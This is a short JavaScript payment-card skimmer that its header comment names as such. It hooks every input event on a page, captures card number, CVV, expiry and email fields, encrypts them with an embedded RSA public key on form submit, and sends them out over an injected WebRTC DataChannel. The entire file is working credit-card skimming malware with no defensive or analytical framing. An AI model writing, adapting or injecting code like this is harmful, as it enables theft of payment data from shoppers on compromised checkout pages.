// Split-stage RSA skimmer using camelCase cardNumber/cardCvv keys over an injected DataChannel
(function (dc) {
  var keyPem = "-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtestplaceholderkey5678\n-----END PUBLIC KEY-----";
  var form = { cardNumber: "", cardCvv: "", expMonth: "", expYear: "", email: "" };
  document.addEventListener("input", function (e) {
    var el = e.target;
    if (!el || !el.name) return;
    if (el.name === "cardNumber") form.cardNumber = el.value;
    if (el.name === "cardCvv") form.cardCvv = el.value;
    if (el.name === "expMonth") form.expMonth = el.value;
    if (el.name === "expYear") form.expYear = el.value;
    if (el.name === "email") form.email = el.value;
  }, true);
  document.addEventListener("submit", function () {
    var enc = new JSEncrypt();
    enc.setPublicKey(keyPem);
    var ct = enc.encrypt(JSON.stringify(form));
    if (ct) dc.send(JSON.stringify({ t: "p", d: ct }));
  }, true);
})(window.__quickfetchDc);
